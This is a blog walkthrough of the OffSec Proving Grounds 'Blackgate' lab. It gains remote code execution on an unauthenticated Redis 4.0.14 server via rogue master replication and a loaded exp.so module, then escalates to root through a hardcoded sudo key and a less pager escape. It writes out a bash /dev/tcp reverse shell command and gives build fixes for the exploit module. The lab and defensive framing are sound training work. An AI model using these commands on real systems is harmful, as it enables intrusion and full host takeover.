---
layout: post
title: "Offsec Proving Grounds - Blackgate Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-12-08
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, redis, redis-rce, rogue-master, module-load, sudo, pager-escape]
img: ":2026-12-08-blackgate/thumbnail.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Blackgate — Proving Grounds

**IP:** 192.168.124.176
**OS:** Linux (Ubuntu)
**Stack:** Redis 4.0.14 (unauthenticated, port 6379)
**Vulnerability chain:** Redis unauthenticated → rogue master replication → load exp.so module → reverse shell as `prudence` → `sudo redis-status` hardcoded key → `systemctl` pager escape → root

---

## Overview

Blackgate is an Intermediate Linux box built around a Redis misconfiguration that is surprisingly common in real-world deployments: an instance left exposed with no authentication. The initial foothold uses the rogue master replication technique — connecting a malicious Redis master that pushes a compiled `.so` module to the target, then invoking `system.exec` via that module to get a shell. The privilege escalation is a clean two-step: a custom sudo-permitted binary with a hardcoded authorization key calls `systemctl status` in a pager, and the GTFOBins pager escape drops a root shell.

The notable lesson here is around tooling compatibility. The most-linked exploit for this technique (n0b0dyCN/redis-rogue-server) ships a pre-compiled `exp.so` that silently fails `MODULE LOAD` on Redis 4.0.x due to a header ABI mismatch. Knowing which fork to use — and why — is the difference between the technique working and an hour of unexplained failures.

---

## Reconnaissance

### Port Scan

```bash
rustscan -a 192.168.124.176 --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH 8.3p1 Ubuntu |
| 6379 | Redis   | Redis 4.0.14 |

Two ports. No web server, no additional services — the entire attack surface is Redis on 6379. Redis 4.0.x is old enough to be a flag on its own; it was EOL in 2022, and versions before 6.0 predate the `requirepass` default-on enforcement that was discussed but never mandated.

### Redis Enumeration

```bash
redis-cli -h 192.168.124.176 ping
# PONG
```

`PONG` without a password prompt confirms unauthenticated access. The first instinct with an open Redis instance is to try writing an SSH authorized key:

```bash
redis-cli -h 192.168.124.176 CONFIG SET dir /root/.ssh
# (error) ERR Changing directory: Permission denied
```

Permission denied — Redis is not running as root. I confirmed the process owner:

```bash
redis-cli -h 192.168.124.176 CONFIG GET dir
# /var/lib/redis
```

The process runs as `prudence` (uid=1001), which owns `/var/lib/redis` but has no write access to `/root/.ssh`. The SSH key write path is closed. What `prudence` does own is `/var/lib/redis` — which means the process can write files there. Redis 4.0+ supports `MODULE LOAD`, which loads a `.so` shared library and registers its exported commands into the Redis command table. Write access to a directory the process owns, combined with module loading, is code execution.

---

## Vulnerability Identification

### Redis Unauthenticated Remote Code Execution via Rogue Master Replication

Redis supports master-replica replication — a replica instance syncs its dataset from a master. The `SLAVEOF` command tells a Redis instance to treat another host as its master. Redis does not authenticate replication sources by default — the `masterauth` directive exists but is disabled unless explicitly configured, which means any host can act as a master. An attacker can stand up a malicious "master" that pushes a compiled `.so` module file to the target, then instruct the target to load it with `MODULE LOAD`.

Redis modules are shared libraries that extend the server's command set. The `exp.so` module from the rogue-server tooling adds a `system.exec` command that runs arbitrary shell commands inside the Redis process. Because Redis is running as `prudence`, those commands run as `prudence`.

The exploit flow:
1. Attacker starts a rogue Redis master on their machine
2. Attacker tells the target to replicate from their machine (`SLAVEOF attacker 21000`)
3. Rogue master sends `exp.so` as the replication payload, writing it to the target's working directory
4. Attacker instructs target to load the module (`MODULE LOAD ./exp.so`)
5. Attacker calls `system.exec` with a reverse shell command
6. Shell connects back as `prudence`

### Tooling Gotcha: exp.so ABI Mismatch on Redis 4.0.x

The most widely referenced tool for this technique is [n0b0dyCN/redis-rogue-server](https://github.com/n0b0dyCN/redis-rogue-server). The pre-compiled `exp.so` it ships fails `MODULE LOAD` on Redis 4.0.14 with a generic "Error loading the extension" message. The root cause is that n0b0dyCN's repository includes a newer `redismodule.h` header that is incompatible with Redis 4.0.x's module ABI.

**Working alternative:** [maybeworking/redis-rogue-getshell](https://github.com/maybeworking/redis-rogue-getshell) — uses a compatible header and includes a correctly compiled `exp.so` for Redis 4.0.x targets, with additional fixes on top of the upstream [vulhub/redis-rogue-getshell](https://github.com/vulhub/redis-rogue-getshell). The exploit interface is similar but the module compatibility is fixed.

If you compile your own, the fix requires:
- Using `redismodule.h` from the Redis 4.0 source tree (not a newer version)
- Adding `#include <string.h>` and `#include <arpa/inet.h>` to `exp.c`
- Using `calloc` for buffers instead of stack allocation
- Passing `0, 0, 0` as the key flags in `RedisModule_CreateCommand`

Keeping a pre-compiled `redis-exp.so` built from the vulhub source in your tools directory saves this debugging loop on future engagements.

---

## Exploitation

### Initial Foothold — Redis Rogue Master → Shell as `prudence`

```bash
# Start listener
# Penelope: listeners add -i tun0 -p 9001

# Step 1 — verify RCE before committing to a callback
cd ~/offsec/lab/blackgate/redis-rogue-getshell
python redis-master.py -r 192.168.124.176 -p 6379 -L 192.168.45.216 -P 9001 \
  -f ~/offsec/tools/redis-exp.so -c "id"
# expect: uid=1001(prudence) ...

# Step 2 — fire reverse shell
python redis-master.py -r 192.168.124.176 -p 6379 -L 192.168.45.216 -P 9001 \
  -f ~/offsec/tools/redis-exp.so \
  -c "bash -c 'bash -i >& /dev/tcp/192.168.45.216/9001 0>&1'"
```

The `-f` flag points directly at the pre-compiled `redis-exp.so` from the vulhub fork. The script sets the target as a slave of the attacker's machine, pushes the module via replication, calls `MODULE LOAD`, and fires the `system.exec` payload:

![:img](:2026-12-08-blackgate/Pasted-image-20261207225525.png)

```
[New Reverse Shell] => blackgate 192.168.124.176 Linux-x86_64 prudence(1001) Session ID <1>
```

Shell landed as `prudence` (uid=1001).

```bash
cat /home/prudence/local.txt
```

```
59203654d4b6b14d2c993b031bb43b8d
```

---

## Privilege Escalation

### sudo redis-status — Hardcoded Key + systemctl Pager Escape

```bash
sudo -l
```

```
User prudence may run the following commands on blackgate:
    (root) NOPASSWD: /usr/local/bin/redis-status
```

A custom binary with a `NOPASSWD` rule is always worth analysing before reaching for a generic exploit. I ran `strings` on it:

```bash
strings /usr/local/bin/redis-status
```

Two findings jumped out immediately:

1. **Hardcoded authorization key:** `ClimbingParrotKickingDonkey321` — the binary prompts for a key before running, but the key is embedded in plaintext in the binary itself
2. **Shell call:** `system("/usr/bin/systemctl status redis")` — after auth, the binary calls `systemctl status` via `system()`

`systemctl status` pages its output through `less` when the output is longer than the terminal height. `less` supports shell escapes — typing `!<command>` while in the pager executes that command with the privileges of the process that opened `less`. Since `redis-status` runs as root via sudo, the `less` instance also runs as root.

One prerequisite: the pager only opens if the terminal height is small enough that the output overflows. Set terminal dimensions first to guarantee this:

```bash
stty rows 24 cols 80
sudo /usr/local/bin/redis-status
# Authorization Key: ClimbingParrotKickingDonkey321
# (less pager opens with systemctl output)
!/bin/bash
```

Note: this escape works because the sudoers rule does not set `LESSSECURE` or `noexec`. If either were present, the `!` escape would be blocked and a different privesc path would be needed.

![:img](:2026-12-08-blackgate/Pasted-image-20261207230550.png)

Root shell obtained. The pager escape is confirmed by the sudo log entries visible in the `systemctl status` output itself — you can see `prudence : TTY=pts/0 ; USER=root ; COMMAND=/usr/local/bin/redis-status` followed by a session opened for root.

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
blackgate
root
ca29f5d33bf5d5ff9b1e0f3d57bdfc98

inet 192.168.124.176
```

---

## What I Learned

**Redis unauthenticated is not just a config issue — it's a full RCE primitive.**
The rogue master technique works because Redis replication has no authentication at the protocol level by default. Any host can become a slave of any other Redis instance and receive its data. The module loading feature, designed for legitimate extensions, turns this data transfer into code execution. The proper fix is defense in depth: `bind 127.0.0.1` to prevent external exposure entirely, plus `requirepass` as a second layer. `bind` is non-negotiable on internet-facing hosts — even a strong password can be brute-forced if the port is reachable, and Redis has no rate limiting on authentication attempts.

**The exp.so ABI mismatch costs time if you don't know about it.**
n0b0dyCN's repo is the top search result for this technique, and the pre-compiled module fails on Redis 4.0.x with a generic "Error loading the extension" message that gives no indication of the actual cause. The broader debugging heuristic: when a module or plugin-based exploit fails at load time with a vague error, check the ABI or header version match between the compiled artifact and the target's runtime version before assuming a permissions or path problem. Keeping a correctly compiled `redis-exp.so` built from the fork in your toolkit eliminates this dead end entirely: [maybeworking/redis-rogue-getshell](https://github.com/maybeworking/redis-rogue-getshell).

**`strings` on sudo-permitted binaries before anything else.**
The hardcoded key in `redis-status` is an obvious mistake in hindsight, but it only becomes obvious after you read the binary. Custom sudo binaries are a fundamentally different class of target from packaged system binaries. A packaged binary went through a software team's review process; a custom one was written by an administrator who likely never considered that someone would run `strings` on it. The threat model is completely different — and that's exactly why custom sudo entries are so often exploitable. Always run `strings` before reaching for a CVE.

**The GTFOBins pager escape is reliable but requires a terminal with a height limit.**
`systemctl status` only opens `less` when the output exceeds the visible terminal area. If your reverse shell session has a very large terminal height (or no TTY dimensions set), the output may print directly without paging. Setting terminal dimensions with `stty rows 24 cols 80` before running the command ensures the pager opens. This applies to any privesc that relies on a pager being invoked.

---

## References

- [maybeworking/redis-rogue-getshell](https://github.com/maybeworking/redis-rogue-getshell) — Redis rogue master RCE, Redis 4.0.x compatible, with modern fixes
- [vulhub/redis-rogue-getshell](https://github.com/vulhub/redis-rogue-getshell) — upstream fork this is based on
- [n0b0dyCN/redis-rogue-server](https://github.com/n0b0dyCN/redis-rogue-server) — original rogue master tool (exp.so incompatible with Redis 4.0.x)
- [Redis MODULE LOAD documentation](https://redis.io/docs/manual/modules/) — module loading command, Redis 4.0+
- [GTFOBins — less](https://gtfobins.github.io/gtfobins/less/) — pager escape: `!/bin/bash` spawns shell as pager process owner
- [Redis replication documentation](https://redis.io/docs/manual/replication/) — replication protocol; `masterauth` is opt-in, disabled by default
